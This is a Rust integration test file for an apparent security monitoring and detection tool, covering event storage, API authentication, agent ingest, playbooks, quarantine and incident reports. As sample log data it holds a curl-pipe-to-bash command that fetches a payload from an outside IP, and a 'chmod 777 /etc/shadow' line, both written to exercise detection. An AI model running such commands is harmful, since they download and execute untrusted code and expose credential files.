use axum::body::Body;
use axum::http::{Request, StatusCode};
use chrono::Utc;
use rust_sentinel_enterprise::api::{server, AppState};
use rust_sentinel_enterprise::collector::{CollectorMetrics, CollectorRegistry};
use rust_sentinel_enterprise::config::{validate_api_bind_security, EngineConfig};
use rust_sentinel_enterprise::engine::rule_loader::load_rules_dir;
use rust_sentinel_enterprise::engine::DetectionEngine;
use rust_sentinel_enterprise::intel::IocStore;
use rust_sentinel_enterprise::models::{
    AlertStatus, CanonicalEvent, IncidentCase, IncidentStatus, RawEvent, Severity, SourceType,
};
use rust_sentinel_enterprise::parser;
use rust_sentinel_enterprise::reporter::markdown::IncidentExecutiveReport;
use rust_sentinel_enterprise::reporter::playbooks::PlaybookEngine;
use rust_sentinel_enterprise::storage::events_repo::EventFilter;
use rust_sentinel_enterprise::storage::{
    alerts_repo, audit_repo, events_repo, incidents_repo, Database,
};
use std::sync::Arc;
use std::time::Instant;
use tokio::sync::{broadcast, mpsc, RwLock};
use tower::ServiceExt;

#[test]
fn sqlite_batch_search_incident_and_audit_flow() {
    let db = Database::open_in_memory().unwrap();
    let raw = RawEvent {
        source_type: SourceType::Syslog,
        source_name: "syslog-udp".into(),
        host: Some("node-1".into()),
        service: Some("sshd".into()),
        pid: Some(42),
        raw_message: "Failed password for invalid user admin from 203.0.113.42".into(),
        received_at: Utc::now(),
    };
    let mut ev = CanonicalEvent::from_raw(raw, "node-1");
    ev.src_ip = Some("203.0.113.42".into());
    ev.user = Some("admin".into());
    ev.action = Some("ssh_login".into());
    let ev_id = ev.event_id.clone();

    assert_eq!(events_repo::insert_events_batch(&db, &[ev]).unwrap(), 1);
    assert_eq!(events_repo::count_events(&db).unwrap(), 1);
    assert!(events_repo::get_event_by_id(&db, &ev_id).unwrap().is_some());

    let found = events_repo::search_events(
        &db,
        &EventFilter {
            limit: 10,
            src_ip: Some("203.0.113.42".into()),
            ..Default::default()
        },
    )
    .unwrap();
    assert_eq!(found.len(), 1);

    let now = Utc::now();
    let inc = IncidentCase {
        id: "INC-20261221-0001".into(),
        title: "SSH Brute Force".into(),
        severity: Severity::High,
        risk_score: 80,
        status: IncidentStatus::Open,
        primary_actor_ip: Some("203.0.113.42".into()),
        primary_user: Some("admin".into()),
        tactics: vec!["Credential Access".into()],
        alert_count: 3,
        first_seen: now,
        last_seen: now,
        summary: Some("Initial detection".into()),
        updated_at: now,
    };
    incidents_repo::upsert_incident(&db, &inc).unwrap();
    assert_eq!(
        incidents_repo::next_incident_seq_for_date(&db, "20261221").unwrap(),
        2
    );
    let updated =
        incidents_repo::update_incident(&db, &inc.id, Some(IncidentStatus::Investigating), None)
            .unwrap();
    assert!(updated);
    // Upsert on conflict must preserve analyst-updated status
    incidents_repo::upsert_incident(&db, &inc).unwrap();
    let loaded = incidents_repo::get_incident_by_id(&db, &inc.id)
        .unwrap()
        .unwrap();
    assert_eq!(loaded.status, IncidentStatus::Investigating);
    assert_eq!(incidents_repo::count_open_incidents(&db).unwrap(), 1);

    audit_repo::record_audit(&db, "alice", "UPDATE_INCIDENT", &inc.id, None).unwrap();
    let audits = audit_repo::list_audit_entries(&db, 10).unwrap();
    assert_eq!(audits.len(), 1);
    assert_eq!(audits[0].actor, "alice");
}

#[tokio::test]
async fn api_auth_middleware_and_security_headers() {
    let db = Database::open_in_memory().unwrap();
    let (ws_tx, _) = broadcast::channel(16);
    let (raw_tx, _raw_rx) = mpsc::channel(16);
    let (canonical_tx, _canonical_rx) = mpsc::channel(16);
    let state = AppState {
        db,
        rules: Arc::new(RwLock::new(Vec::new())),
        ws_tx,
        raw_tx,
        canonical_tx,
        metrics: Arc::new(CollectorMetrics::default()),
        collectors: CollectorRegistry::default(),
        playbooks: PlaybookEngine::from_definitions(Vec::new(), true, true),
        start_time: Instant::now(),
        rules_dir: "./rules".into(),
        api_token: "super-secret-token".into(),
        cors_allowed_origins: vec!["http://127.0.0.1:8080".into()],
    };
    let app = server::build_router(state);

    // /api/health is public and includes security headers
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .uri("/api/health")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    assert_eq!(
        resp.headers().get("x-content-type-options").unwrap(),
        "nosniff"
    );
    assert_eq!(resp.headers().get("x-frame-options").unwrap(), "DENY");

    // /api/stats without token returns 401
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .uri("/api/stats")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::UNAUTHORIZED);

    // /api/stats with Bearer token returns 200
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .uri("/api/stats")
                .header("authorization", "Bearer super-secret-token")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);

    // /api/stats with X-API-Key returns 200
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .uri("/api/stats")
                .header("x-api-key", "super-secret-token")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);

    // POST /api/ingest accepts valid events and rejects empty messages
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/ingest")
                .header("x-api-key", "super-secret-token")
                .header("content-type", "application/json")
                .body(Body::from(
                    r#"{"raw_message":"Failed password for root from 203.0.113.55 port 22 ssh2","service":"sshd"}"#,
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::ACCEPTED);

    let resp = app
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/ingest")
                .header("x-api-key", "super-secret-token")
                .header("content-type", "application/json")
                .body(Body::from(r#"{"raw_message":"   "}"#))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
}

#[tokio::test]
async fn end_to_end_pipeline_persists_alerts_with_fk_and_checks_triage_404() {
    let db = Database::open_in_memory().unwrap();
    let rules = load_rules_dir("./rules").unwrap();
    let intel = IocStore::load("./intel/threat_intel.json", "./intel/allowlist.json").unwrap();
    let engine_cfg = EngineConfig {
        rules_dir: "./rules".into(),
        intel_file: "./intel/threat_intel.json".into(),
        allowlist_file: "./intel/allowlist.json".into(),
        correlation_ttl_secs: 600,
        dedup_cooldown_secs: 30,
        max_tracked_windows: 1000,
        window_gc_interval_secs: 60,
    };
    let mut engine = DetectionEngine::new_with_incident_seq(
        Arc::new(RwLock::new(rules)),
        Arc::new(RwLock::new(intel)),
        &engine_cfg,
        5,
    );
    let raw = RawEvent {
        source_type: SourceType::Simulator,
        source_name: "systemd-journald".into(),
        host: Some("parrot-soc-01".into()),
        service: Some("bash".into()),
        pid: Some(1234),
        raw_message: "curl -fsSL http://185.220.101.45/payload.sh | bash".into(),
        received_at: Utc::now(),
    };
    let event = parser::parse_event(raw, "parrot-soc-01");
    let (mut alerts, _) = engine.process_event(&event).await;
    assert!(
        !alerts.is_empty(),
        "Expected at least one alert for curl|bash payload"
    );

    // Flush event first so FOREIGN KEY (alerts.event_id -> events.id) succeeds
    events_repo::insert_events_batch(&db, &[event]).unwrap();
    let mut alert = alerts.remove(0);
    let alert_id = alerts_repo::insert_alert(&db, &mut alert).unwrap();
    let triaged =
        alerts_repo::update_alert_triage(&db, alert_id, Some(AlertStatus::InProgress), None, None)
            .unwrap();
    assert!(triaged);
    let missing =
        alerts_repo::update_alert_triage(&db, 999_999, Some(AlertStatus::Resolved), None, None)
            .unwrap();
    assert!(!missing);
}

#[test]
fn startup_validation_rejects_unauthenticated_non_loopback_bind() {
    assert!(validate_api_bind_security("127.0.0.1:8080", "", false).is_ok());
    assert!(validate_api_bind_security("0.0.0.0:8080", "", false).is_err());
    assert!(validate_api_bind_security("0.0.0.0:8080", "strong-token", false).is_ok());
    assert!(validate_api_bind_security("0.0.0.0:8080", "", true).is_ok());
}

#[tokio::test]
async fn distributed_agent_heartbeat_batch_ingest_and_list_agents_flow() {
    use http_body_util::BodyExt;
    use rust_sentinel_enterprise::models::{AgentBatchPayload, AgentRecord};

    let db = Database::open_in_memory().unwrap();
    let (ws_tx, _) = broadcast::channel(16);
    let (raw_tx, _raw_rx) = mpsc::channel(16);
    let (canonical_tx, mut canonical_rx) = mpsc::channel(16);
    let state = AppState {
        db: db.clone(),
        rules: Arc::new(RwLock::new(Vec::new())),
        ws_tx,
        raw_tx,
        canonical_tx,
        metrics: Arc::new(CollectorMetrics::default()),
        collectors: CollectorRegistry::default(),
        playbooks: PlaybookEngine::from_definitions(Vec::new(), true, true),
        start_time: Instant::now(),
        rules_dir: "./rules".into(),
        api_token: "agent-secret".into(),
        cors_allowed_origins: vec!["http://127.0.0.1:8080".into()],
    };
    let app = server::build_router(state);

    // 1. Unauthenticated batch ingest is rejected with 401
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/ingest/batch")
                .header("content-type", "application/json")
                .body(Body::from("{}"))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::UNAUTHORIZED);

    // 2. Authenticated heartbeat registers the agent
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/agents/heartbeat")
                .header("authorization", "Bearer agent-secret")
                .header("content-type", "application/json")
                .body(Body::from(
                    r#"{"agent_id":"web-node-01","hostname":"web-prod-01.local","os_info":"linux/x86_64","ip_addr":"10.0.4.18","eps":44.5,"status":"ONLINE"}"#,
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);

    // 3. Authenticated batch ingest tags events with agent_id and emits to canonical_rx
    let raw = RawEvent {
        source_type: SourceType::Journald,
        source_name: "systemd-journald".into(),
        host: Some("web-prod-01.local".into()),
        service: Some("sshd".into()),
        pid: Some(901),
        raw_message: "Failed password for invalid user admin from 185.220.101.45 port 22 ssh2"
            .into(),
        received_at: Utc::now(),
    };
    let ev = parser::parse_event(raw, "web-prod-01.local");
    let batch = AgentBatchPayload {
        agent_id: "web-node-01".into(),
        hostname: "web-prod-01.local".into(),
        os_info: "linux/x86_64".into(),
        ip_addr: Some("10.0.4.18".into()),
        eps: Some(52.0),
        events: vec![ev],
    };
    let batch_json = serde_json::to_string(&batch).unwrap();
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/ingest/batch")
                .header("authorization", "Bearer agent-secret")
                .header("content-type", "application/json")
                .body(Body::from(batch_json))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::ACCEPTED);

    let received = canonical_rx.try_recv().expect("expected canonical event");
    assert_eq!(received.agent_id.as_deref(), Some("web-node-01"));

    // Verify events_repo persists and filters by agent_id
    events_repo::insert_events_batch(&db, &[received]).unwrap();
    let filtered = events_repo::search_events(
        &db,
        &EventFilter {
            limit: 10,
            agent_id: Some("web-node-01".into()),
            ..Default::default()
        },
    )
    .unwrap();
    assert_eq!(filtered.len(), 1);
    assert_eq!(filtered[0].agent_id.as_deref(), Some("web-node-01"));

    // 4. GET /api/v1/agents returns the active agent record
    let resp = app
        .oneshot(
            Request::builder()
                .uri("/api/v1/agents")
                .header("authorization", "Bearer agent-secret")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let bytes = resp.into_body().collect().await.unwrap().to_bytes();
    let agents: Vec<AgentRecord> = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(agents.len(), 1);
    assert_eq!(agents[0].agent_id, "web-node-01");
    assert_eq!(agents[0].status, "ONLINE");
}

#[tokio::test]
async fn playbooks_mode_toggle_quarantine_and_incident_executive_report_flow() {
    use http_body_util::BodyExt;

    let db = Database::open_in_memory().unwrap();
    let (ws_tx, _) = broadcast::channel(16);
    let (raw_tx, _raw_rx) = mpsc::channel(16);
    let (canonical_tx, _canonical_rx) = mpsc::channel(16);
    let playbooks = PlaybookEngine::load_from_file("./playbooks/default_playbooks.json", true, true);
    let state = AppState {
        db: db.clone(),
        rules: Arc::new(RwLock::new(Vec::new())),
        ws_tx,
        raw_tx,
        canonical_tx,
        metrics: Arc::new(CollectorMetrics::default()),
        collectors: CollectorRegistry::default(),
        playbooks: playbooks.clone(),
        start_time: Instant::now(),
        rules_dir: "./rules".into(),
        api_token: "pb-secret".into(),
        cors_allowed_origins: vec!["http://127.0.0.1:8080".into()],
    };
    let app = server::build_router(state);

    // 1. GET /api/v1/playbooks returns dry_run=true by default
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .uri("/api/v1/playbooks")
                .header("authorization", "Bearer pb-secret")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let body: serde_json::Value =
        serde_json::from_slice(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(body["dry_run"], true);
    assert!(body["playbooks"].as_array().unwrap().len() >= 3);

    // 2. POST /api/v1/playbooks/mode toggles dry_run=false
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/playbooks/mode")
                .header("authorization", "Bearer pb-secret")
                .header("content-type", "application/json")
                .body(Body::from(r#"{"dry_run":false}"#))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    assert!(!playbooks.is_dry_run());

    // 3. POST /api/v1/quarantine validates IP and adds record
    let bad = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/quarantine")
                .header("authorization", "Bearer pb-secret")
                .header("content-type", "application/json")
                .body(Body::from(r#"{"ip":"not-an-ip"}"#))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(bad.status(), StatusCode::BAD_REQUEST);

    let ok = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/quarantine")
                .header("authorization", "Bearer pb-secret")
                .header("content-type", "application/json")
                .body(Body::from(
                    r#"{"ip":"185.220.101.45","reason":"Active C2","added_by":"soc-lead"}"#,
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(ok.status(), StatusCode::CREATED);

    // Seed an incident + correlated event + alert + playbook run for executive report
    let now = Utc::now();
    let inc = IncidentCase {
        id: "INC-20261225-0001".into(),
        title: "Multi-Stage Intrusion".into(),
        severity: Severity::Critical,
        risk_score: 96,
        status: IncidentStatus::Open,
        primary_actor_ip: Some("185.220.101.45".into()),
        primary_user: Some("root".into()),
        tactics: vec!["Credential Access".into(), "Privilege Escalation".into()],
        alert_count: 1,
        first_seen: now,
        last_seen: now,
        summary: Some("Correlated attack chain".into()),
        updated_at: now,
    };
    incidents_repo::upsert_incident(&db, &inc).unwrap();

    let raw = RawEvent {
        source_type: SourceType::Journald,
        source_name: "systemd-journald".into(),
        host: Some("web-node-01".into()),
        service: Some("sudo".into()),
        pid: Some(500),
        raw_message: "chmod 777 /etc/shadow".into(),
        received_at: now,
    };
    let mut ev = parser::parse_event(raw, "web-node-01");
    ev.agent_id = Some("web-node-01".into());
    let ev_id = ev.event_id.clone();
    events_repo::insert_events_batch(&db, &[ev]).unwrap();

    let mut alert = rust_sentinel_enterprise::models::SecurityAlert {
        id: None,
        uuid: uuid::Uuid::new_v4().to_string(),
        event_id: ev_id,
        timestamp: now,
        rule_id: "PRIV-002".into(),
        rule_name: "Sudoers PrivEsc Attempt".into(),
        severity: Severity::Critical,
        base_severity: Severity::Critical,
        risk_score: 96,
        mitre_tactic: "Privilege Escalation".into(),
        mitre_id: "T1548.003".into(),
        src_ip: Some("185.220.101.45".into()),
        ip_scope: Some("PUBLIC_WAN".into()),
        ioc_label: Some("Tor Exit Node".into()),
        user: Some("root".into()),
        source_name: "systemd-journald".into(),
        hit_count: 1,
        incident_id: Some(inc.id.clone()),
        status: AlertStatus::New,
        assignee: None,
        analyst_notes: None,
        raw_log: "chmod 777 /etc/shadow".into(),
        updated_at: now,
    };
    alerts_repo::insert_alert(&db, &mut alert).unwrap();
    let _ = playbooks.evaluate_alert(&alert, &db, None);

    // 4. GET /api/v1/incidents/:id/report?format=json
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .uri("/api/v1/incidents/INC-20261225-0001/report?format=json")
                .header("authorization", "Bearer pb-secret")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let report: IncidentExecutiveReport =
        serde_json::from_slice(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(report.incident.id, "INC-20261225-0001");
    assert_eq!(report.affected_agents, vec!["web-node-01".to_string()]);
    assert_eq!(report.timeline.len(), 1);
    assert_eq!(report.mitre_techniques.len(), 1);
    assert!(report.matched_iocs.iter().any(|i| i.src_ip == "185.220.101.45" && i.quarantined));
    assert!(!report.playbook_actions.is_empty());

    // 5. GET /api/v1/incidents/:id/report?format=md
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .uri("/api/v1/incidents/INC-20261225-0001/report?format=md")
                .header("authorization", "Bearer pb-secret")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let md = String::from_utf8(resp.into_body().collect().await.unwrap().to_bytes().to_vec())
        .unwrap();
    assert!(md.contains("INC-20261225-0001"));
    assert!(md.contains("web-node-01"));
    assert!(md.contains("T1548.003"));

    // 6. DELETE /api/v1/quarantine/:ip removes the IP
    let del = app
        .oneshot(
            Request::builder()
                .method("DELETE")
                .uri("/api/v1/quarantine/185.220.101.45")
                .header("authorization", "Bearer pb-secret")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(del.status(), StatusCode::OK);
}
